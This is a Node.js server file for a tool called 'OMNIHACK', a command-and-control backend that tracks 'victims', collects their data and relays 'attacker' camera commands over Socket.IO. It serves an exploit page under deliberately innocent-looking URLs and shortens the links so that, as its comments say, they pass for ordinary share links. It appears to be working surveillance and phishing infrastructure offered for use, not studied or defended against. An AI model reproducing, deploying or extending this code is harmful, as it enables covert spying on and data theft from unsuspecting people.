const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server, { cors: { origin: '*' } });

app.use(express.json());
app.use(express.static('public'));

if (!fs.existsSync('data')) fs.mkdirSync('data');

function getUsers() {
  if (fs.existsSync('data/users.json')) {
    return JSON.parse(fs.readFileSync('data/users.json', 'utf8'));
  }
  return {};
}
function saveUsers(users) {
  fs.writeFileSync('data/users.json', JSON.stringify(users, null, 2));
}

app.post('/api/signup', (req, res) => {
  const { username, code } = req.body;
  const users = getUsers();
  if (users[username]) {
    return res.json({ ok: false, error: 'Username exists' });
  }
  users[username] = { code, victims: {}, createdAt: new Date().toISOString() };
  saveUsers(users);
  res.json({ ok: true, token: username + ':' + code });
});

app.post('/api/login', (req, res) => {
  const { username, code } = req.body;
  const users = getUsers();
  if (users[username] && users[username].code === code) {
    res.json({ ok: true, token: username + ':' + code });
  } else {
    res.json({ ok: false, error: 'Wrong username or code' });
  }
});

function auth(req, res, next) {
  const token = req.headers['x-token'] || req.query.token;
  if (!token) return res.json({ ok: false, error: 'No token' });
  const [username, code] = token.split(':');
  const users = getUsers();
  if (users[username] && users[username].code === code) {
    req.username = username;
    next();
  } else {
    res.json({ ok: false, error: 'Invalid token' });
  }
}

app.get('/api/victims', auth, (req, res) => {
  const users = getUsers();
  res.json({ ok: true, victims: users[req.username].victims });
});

app.post('/api/victim', auth, (req, res) => {
  const { victimId, name } = req.body;
  const users = getUsers();
  users[req.username].victims[victimId] = { name, connected: false, createdAt: new Date().toISOString() };
  saveUsers(users);
  res.json({ ok: true });
});

app.delete('/api/victim', auth, (req, res) => {
  const { victimId } = req.body;
  const users = getUsers();
  delete users[req.username].victims[victimId];
  saveUsers(users);
  res.json({ ok: true });
});

app.get('/api/data/:victimId/:type', auth, (req, res) => {
  const file = `data/${req.username}_${req.params.victimId}_${req.params.type}.json`;
  if (fs.existsSync(file)) {
    res.json(JSON.parse(fs.readFileSync(file, 'utf8')));
  } else {
    res.json([]);
  }
});

app.post('/api/victim/data', (req, res) => {
  const { victimId, type, data, ts } = req.body;
  if (!victimId || !type) return res.json({ ok: false });
  const file = `data/victim_${victimId}_${type}.json`;
  let existing = [];
  if (fs.existsSync(file)) existing = JSON.parse(fs.readFileSync(file, 'utf8'));
  existing.push({ data, ts: ts || Date.now(), receivedAt: new Date().toISOString() });
  if (existing.length > 2000) existing = existing.slice(-2000);
  fs.writeFileSync(file, JSON.stringify(existing, null, 2));
  io.to(`attacker_${victimId}`).emit('victim:data', { victimId, type, payload: data });
  res.json({ ok: true });
});

app.get('/api/victim/data/:victimId/:type', (req, res) => {
  const file = `data/victim_${req.params.victimId}_${req.params.type}.json`;
  const all = fs.existsSync(file) ? JSON.parse(fs.readFileSync(file, 'utf8')) : [];
  res.json(req.query.last === '1' ? (all.length ? [all[all.length - 1]] : []) : all);
});

// Combined sender + live dashboard (ONE link)
app.get('/control', (req, res) => res.sendFile(path.join(__dirname, 'public', 'control.html')));
app.get('/control/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'control.html')));
// Innocent-looking victim links (no "omnihack" / "game" in the path)
app.get('/funny/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'exploit.html')));
app.get('/v/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'exploit.html')));
// Short-link maker (is.gd) so the sent link looks like a normal share link
app.post('/api/shorten', (req, res) => {
  const url = req.body.url, name = (req.body.name || 'funny' + Math.random().toString(36).slice(2, 7)).replace(/[^a-zA-Z0-9]/g, '');
  require('https').get(`https://is.gd/create.php?format=simple&url=${encodeURIComponent(url)}&shorturl=${name}`, r => {
    let d = ''; r.on('data', c => d += c); r.on('end', () => res.json({ short: d.trim() }));
  }).on('error', () => res.json({ short: url }));
});

app.get('/ping', (req, res) => res.json({ ok: true }));

// Self-ping every 60s so Render never sleeps
setInterval(() => {
  try { require('https').get('https://omnihack-szgw.onrender.com/ping', () => {}).on('error', () => {}); } catch (e) {}
}, 60000);
app.get('/game/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'exploit.html')));
app.get('/exploit/:id', (req, res) => res.redirect(`/game/${req.params.id}`));
app.get('/dashboard/:id', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));
app.get('/login', (req, res) => res.sendFile(path.join(__dirname, 'public', 'login.html')));
app.get('/', (req, res) => res.redirect('/login'));

io.on('connection', (socket) => {
  socket.on('victim:join', ({ victimId, token }) => {
    socket.join(`victim_${victimId}`);
    socket.emit('victim:joined', { victimId });
    io.to(`attacker_${victimId}`).emit('victim:status', { connected: true });
    const [username] = token.split(':');
    const users = getUsers();
    if (users[username] && users[username].victims[victimId]) {
      users[username].victims[victimId].connected = true;
      users[username].victims[victimId].lastSeen = new Date().toISOString();
      saveUsers(users);
    }
  });

  socket.on('attacker:join', ({ victimId }) => {
    socket.join(`attacker_${victimId}`);
  });

  socket.on('attacker:stop', (victimId) => {
    io.to(`victim_${victimId}`).emit('attacker:stop', {});
  });

  socket.on('attacker:camera', ({ victimId, camera }) => {
    io.to(`victim_${victimId}`).emit('attacker:camera', { camera });
  });

  socket.on('victim:data', ({ victimId, token, type, payload }) => {
    const [username] = token.split(':');
    const file = `data/${username}_${victimId}_${type}.json`;
    let existing = [];
    if (fs.existsSync(file)) existing = JSON.parse(fs.readFileSync(file, 'utf8'));
    existing.push({ ...payload, receivedAt: new Date().toISOString() });
    fs.writeFileSync(file, JSON.stringify(existing, null, 2));
    io.to(`attacker_${victimId}`).emit('victim:data', { victimId, type, payload });
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`⚡ OMNIHACK on port ${PORT}`);
});